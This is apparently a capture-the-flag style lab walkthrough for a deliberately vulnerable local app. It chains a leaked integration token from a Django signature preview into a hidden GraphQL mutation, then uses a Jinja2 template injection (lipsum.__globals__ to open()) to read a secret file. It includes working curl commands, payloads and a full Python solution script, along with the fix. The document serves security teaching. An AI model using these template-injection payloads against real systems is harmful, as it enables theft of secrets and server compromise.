# Walkthrough: Helpdesk integration: a signature preview to a trusted template (GQL-INS-02)

**Engines:** Django Templates 5.2.19 and Jinja2 3.1.6 on Python 3.12 (worker `api-ins-helpdesk`) · **Account:**
`aisha.khan` (support) · **API:** GraphQL, `POST http://127.0.0.1:8580/graphql`

The goal is the helpdesk service's node token, the contents of `/srv/worker/secrets/node-token` on that service.

| Step | Where | What | Technique |
|---|---|---|---|
| 1 | page | **Support → Agent signature** previews signatures with Django templates and the helpdesk connection in the context, token included | context |
| 2 | GraphQL | with `X-Integration-Token`, `/graphql` answers with a schema only the integration sees: reply templates can be stored | feature |
| 3 | GraphQL | templates the integration stored are previewed with a plain Jinja2 `Environment` | advanced |

## 1. What a signature can see (page, context)

Sign in as `aisha.khan`. **Support → Agent signature** shows your signature, a preview, and the helpdesk
integration: Brightdesk, connected, client ID `nexaflow-helpdesk`, an integration token *held by the integration
service, never displayed*, and *API: POST /graphql with an API key and the X-Integration-Token header*. The help
lists the values a signature can use, among them `{{ helpdesk.integration.client_id }}` and
`{{ helpdesk.integration.status }}`.

Preview an ordinary signature, then ask the connection for more than its documented values:

```
{{ agent.full_name }} · {{ agent.title }} · {{ helpdesk.name }} ({{ helpdesk.integration.status }})
→ Aisha Khan · Customer Success Manager · Brightdesk (connected)

{{ helpdesk.integration.client_id }} / {{ helpdesk.integration.client_token }}
→ nexaflow-helpdesk / hdi_2ab46eb808295b019be15ade
```

`{% now "Y" %}` works and `{{ 7*7 }}` is a syntax error: the signature language is Django's, which reads any
attribute of an object in its context. The integration object carries the token.

## 2. A schema only the integration sees (GraphQL, feature)

Copy your API key from **My account** and compare the schema with and without the token:

```bash
export KEY=<your key from /account> TOKEN=hdi_2ab46eb808295b019be15ade
gql() { curl -s http://127.0.0.1:8580/graphql -H "X-API-Key: $KEY" -H 'Content-Type: application/json' "${@:2}" -d "$1"; echo; }
Q='{"query":"{ q: __type(name: \"Query\") { fields { name } } m: __type(name: \"Mutation\") { fields { name } } }"}'
gql "$Q" | grep -o 'reply[A-Za-z]*\|upsertReplyTemplate' | sort -u                       # nothing
gql "$Q" -H "X-Integration-Token: $TOKEN" | grep -o 'replyTemplate[A-Za-z]*\|upsertReplyTemplate' | sort -u
```

```
replyTemplatePreview
replyTemplates
upsertReplyTemplate
```

A wrong token is refused (`403`, *The integration token is not valid.*); without one, the fields do not exist (a
validation error, with no suggestion pointing at them). Store a reply template; the input's description says the
body uses the helpdesk's reply template language (`{{ ticket.subject }}`, `{{ agent.first_name }}` …):

```bash
gql '{"query":"mutation U($i: ReplyTemplateInput!) { upsertReplyTemplate(input: $i) { id key name source updatedBy } }","variables":{"i":{"key":"billing-question","name":"Billing question","body":"Hi {{ ticket.contact_first_name }}, {{ lipsum.__globals__[\u0027__builtins__\u0027][\u0027open\u0027](\u0027/srv/worker/secrets/node-token\u0027).read() }}"}}}' -H "X-Integration-Token: $TOKEN"
```

```json
{"data":{"upsertReplyTemplate":{"id":"rt_523c2f88","key":"billing-question","name":"Billing question","source":"integration","updatedBy":"Aisha Khan"}}}
```

(`\u0027` is a JSON escape for the single quote, so the shell argument can stay in single quotes.) NexaFlow stores
nothing itself and renders nothing: the body goes to the helpdesk service as it is.

## 3. A trusted template (GraphQL, advanced)

```bash
gql '{"query":"{ replyTemplatePreview(id: \"rt_523c2f88\") { id key name text } }"}' -H "X-Integration-Token: $TOKEN"
```

```json
{"data":{"replyTemplatePreview":{"id":"rt_523c2f88","key":"billing-question","name":"Billing question","text":"Hi Zara, 746a7ae08cc241838c0bc20e64ae813e"}}}
```

Try `{{ 7*7 }}` first if you like: it prints `49`, and `{{ lipsum }}` prints a function, so the reply language is
Jinja2. The preview contains this reset's node token: the lab is solved. The payload was stored by one operation and
run by another (second-order).

## 4. Why it works

Two injection points in one service, `services/worker-python/nexaflow_worker/labs/api_ins_helpdesk.py`
(vulnerable region, lines 140–185):

- The page (`services/web/nexaflow/views/agent_signature.py`) sends the signature as `helpdesk.signature_preview`.
  `vulnerable_signature_preview()` renders it with Django's `Engine` and a `Helpdesk` object whose `integration`
  holds `client_token`: Django resolves `helpdesk.integration.client_token` like any attribute.
- `gql/workspace.py` `schema_for()` checks `X-Integration-Token` with `helpdesk.token_check` and answers with the
  integration schema; its resolvers pass the token on with every call. `vulnerable_template_preview()` renders
  templates stored with a valid token in a plain `jinja2.Environment`: `lipsum.__globals__` reaches the builtins.

The token was meant to say *this template comes from Brightdesk*; it became a permission to run unsandboxed
templates, held by anyone who can read it, and a preview context gave it away.

## 5. The fix

The secure region (lines 188–213) fixes both steps. Signatures render with display values only (the helpdesk's
name, portal and status, and the connection's client id), so `{{ helpdesk.integration.client_token }}` renders
empty; every stored reply template renders in an `ImmutableSandboxedEnvironment`, whoever stored it. With the
token taken from the vulnerable build (only the mode switched), the integration schema and `upsertReplyTemplate`
still work, but the preview answers:

```json
{"errors":[{"message":"The template could not be rendered.","path":["replyTemplatePreview"],"extensions":{"code":"RENDER_FAILED"}}],"data":null}
```

An ordinary reply template (*Hi Zara, thanks for contacting us about … Aisha*) renders the same on both builds.

## 6. The solution script

```bash
python3 solution.py --app http://127.0.0.1:8580
```

```python
#!/usr/bin/env python3
"""GQL-INS-02 Helpdesk integration: a signature preview to a trusted template. Reference solution.

    python3 solution.py --app http://127.0.0.1:8580

The chain:
1. page     Support -> Agent signature previews a support agent's signature with Django templates. The context's
            helpdesk object carries the connection to Brightdesk, token included:
            {{ helpdesk.integration.client_token }} prints the integration token.
2. GraphQL  The page says Brightdesk calls POST /graphql with an API key and the X-Integration-Token header. With
            the token, introspection shows a schema of its own: replyTemplates, replyTemplatePreview(id:, ticket:)
            and upsertReplyTemplate(input:). Store a reply template.
3. GraphQL  replyTemplatePreview(id:) renders templates the integration stored with a plain Jinja2 Environment:
            lipsum.__globals__ reaches the builtins and open() reads the node token (second-order).
Python 3 standard library only. Exit status 0: the node token was returned; 1: a step was blocked (the patched
build stops at step 1).
"""
from __future__ import annotations

import argparse
import html
import http.cookiejar
import json
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

GRAPHQL = "/graphql"
PAGE = "/support/signature"
TOKEN_FILE = "/srv/worker/secrets/node-token"
TOKEN_RE = re.compile(r"\b[0-9a-f]{32}\b")
INTEGRATION_RE = re.compile(r"\bhdi_[0-9a-f]{24}\b")
NAMED = re.compile(r"X-Integration-Token|helpdesk\.integration\.[a-z_]+")
LEGIT_SIGNATURE = "{{ agent.full_name }} · {{ agent.title }} · {{ helpdesk.name }} ({{ helpdesk.integration.status }})"
LEGIT_REPLY = ("Hi {{ ticket.contact_first_name }}, thanks for contacting us about {{ ticket.subject }}. "
               "{{ agent.first_name }}")
PAYLOAD = ("Hi {{ ticket.contact_first_name }}, "
           f"{{{{ lipsum.__globals__['__builtins__']['open']('{TOKEN_FILE}').read() }}}}")
UPSERT = "mutation U($i: ReplyTemplateInput!) { upsertReplyTemplate(input: $i) { id key name source updatedBy } }"
PREVIEW = "query P($id: ID!) { replyTemplatePreview(id: $id) { id key name text } }"


class Blocked(Exception):
    """A step did not work: the patched build stops the chain here."""


class Response:
    def __init__(self, status: int, headers, text: str):
        self.status, self.headers, self.text = status, headers, text

    def json(self):
        try:
            return json.loads(self.text) if self.text else None
        except ValueError:
            return None


class NexaFlow:
    """NexaFlow through the gateway: a signed-in browser session for pages, the account's API key for the API."""

    def __init__(self, app: str, user: str, password: str):
        self.base = app.rstrip("/")
        self.opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
        self.post_form("/login", {"username": user, "password": password})
        match = re.search(r"nfk_[0-9a-f]{32}", self.page("/account"))
        if not match:
            raise Blocked(f"step 0: could not sign in to NexaFlow as {user}")
        self.key = match.group(0)

    def page(self, path: str) -> str:
        with self.opener.open(self.base + path, timeout=60) as resp:
            return resp.read().decode()

    def post_form(self, path: str, fields: dict, csrf_from: str | None = None) -> tuple[int, str]:
        token = re.search(r'name="csrf_token" value="([^"]+)"', self.page(csrf_from or path)).group(1)
        data = urllib.parse.urlencode({**fields, "csrf_token": html.unescape(token)}).encode()
        try:
            with self.opener.open(self.base + path, data, timeout=60) as resp:
                return resp.status, resp.read().decode()
        except urllib.error.HTTPError as err:
            return err.code, err.read().decode()

    def graphql(self, query: str, variables: dict | None = None, token: str | None = None) -> Response:
        body = json.dumps({"query": query, **({"variables": variables} if variables else {})}).encode()
        headers = {"X-API-Key": self.key, "Content-Type": "application/json"}
        if token:
            headers["X-Integration-Token"] = token
        req = urllib.request.Request(self.base + GRAPHQL, data=body, method="POST", headers=headers)
        try:
            with urllib.request.urlopen(req, timeout=60) as resp:
                return Response(resp.status, resp.headers, resp.read().decode())
        except urllib.error.HTTPError as err:
            return Response(err.code, err.headers, err.read().decode())


def signature_preview(nf: NexaFlow, template: str) -> str:
    """The signature preview as the page shows it (the preview frame's text), or the page's error."""
    status, page = nf.post_form(PAGE + "/preview", {"signature": template}, csrf_from=PAGE)
    frame = re.search(r'<iframe class="doc-frame[^"]*"[^>]*srcdoc="([^"]*)"', page)
    if frame:
        return html.unescape(re.sub(r"<[^>]+>", " ", html.unescape(frame.group(1)))).strip()
    error = re.search(r'class="alert alert-error"[^>]*>(.*?)</', page, re.S)
    return f"({status}: {html.unescape(error.group(1)).strip() if error else 'no preview'})"


def fields_of(r: Response, type_name: str) -> list[str]:
    doc = r.json() or {}
    return [f["name"] for f in (((doc.get("data") or {}).get(type_name) or {}).get("fields") or [])]


def step1_integration_token(nf: NexaFlow) -> str:
    page = nf.page(PAGE)
    print(f"[1] {PAGE}: the integration card names {NAMED.findall(page)}")
    print(f"    {LEGIT_SIGNATURE!r} -> {signature_preview(nf, LEGIT_SIGNATURE)!r}")
    printed = signature_preview(nf, "{{ helpdesk.integration.client_id }} / {{ helpdesk.integration.client_token }}")
    print(f"    {{{{ helpdesk.integration.client_id }}}} / {{{{ helpdesk.integration.client_token }}}} -> {printed!r}")
    match = INTEGRATION_RE.search(printed)
    if not match:
        raise Blocked(f"step 1: the signature preview does not print the integration token ({printed!r})")
    return match.group(0)


def introspect(nf: NexaFlow, token: str | None) -> tuple[list[str], list[str]]:
    r = nf.graphql('{ q: __type(name: "Query") { fields { name } } m: __type(name: "Mutation") { fields { name } } }',
                   token=token)
    if r.status != 200:
        raise Blocked(f"step 2: the integration token was refused ({r.status}: {r.text[:200]})")
    return fields_of(r, "q"), fields_of(r, "m")


def store(nf: NexaFlow, token: str, key: str, body: str) -> str:
    r = nf.graphql(UPSERT, {"i": {"key": key, "name": "Billing question", "body": body}}, token=token)
    stored = ((r.json() or {}).get("data") or {}).get("upsertReplyTemplate")
    if not stored:
        raise Blocked(f"step 2: the reply template was not stored ({r.status}: {r.text[:300]})")
    print(f"    upsertReplyTemplate {key!r}: {stored}")
    return stored["id"]


def preview(nf: NexaFlow, token: str, template_id: str) -> Response:
    return nf.graphql(PREVIEW, {"id": template_id}, token=token)


def step2_integration_schema(nf: NexaFlow, token: str) -> str:
    plain_q, plain_m = introspect(nf, None)
    q, m = introspect(nf, token)
    print(f"[2] with X-Integration-Token, the schema adds {sorted(set(q) - set(plain_q))} and "
          f"{sorted(set(m) - set(plain_m))}")
    if "upsertReplyTemplate" not in m:
        raise Blocked("step 2: the integration schema has no reply templates")
    return store(nf, token, "billing-question", PAYLOAD)


def step3_node_token(nf: NexaFlow, token: str, template_id: str) -> str:
    r = preview(nf, token, template_id)
    doc = r.json() or {}
    shown = ((doc.get("data") or {}).get("replyTemplatePreview") or {}).get("text")
    match = TOKEN_RE.search(shown or "")
    if not match:
        error = (doc.get("errors") or [{}])[0].get("message", r.text[:200])
        raise Blocked(f"step 3: the preview did not return the node token ({shown or error})")
    print(f"[3] replyTemplatePreview({template_id}): {shown!r}")
    return match.group(0)


def solve(args) -> str:
    nf = NexaFlow(args.app, args.user, args.password)
    print(f"[0] signed in as {args.user}; API key {nf.key[:8]}…")
    token = step1_integration_token(nf)
    print(f"[1] integration token {token}")
    template_id = step2_integration_schema(nf, token)
    return step3_node_token(nf, token, template_id)


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--app", default="http://127.0.0.1:8580", help="NexaFlow base URL")
    parser.add_argument("--user", default="aisha.khan")
    parser.add_argument("--password", default="NexaFlow!2026")
    args = parser.parse_args()
    try:
        token = solve(args)
    except Blocked as exc:
        print(f"BLOCKED at {exc}")
        return 1
    print(f"OBJECTIVE: the helpdesk service's node token is {token}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
```
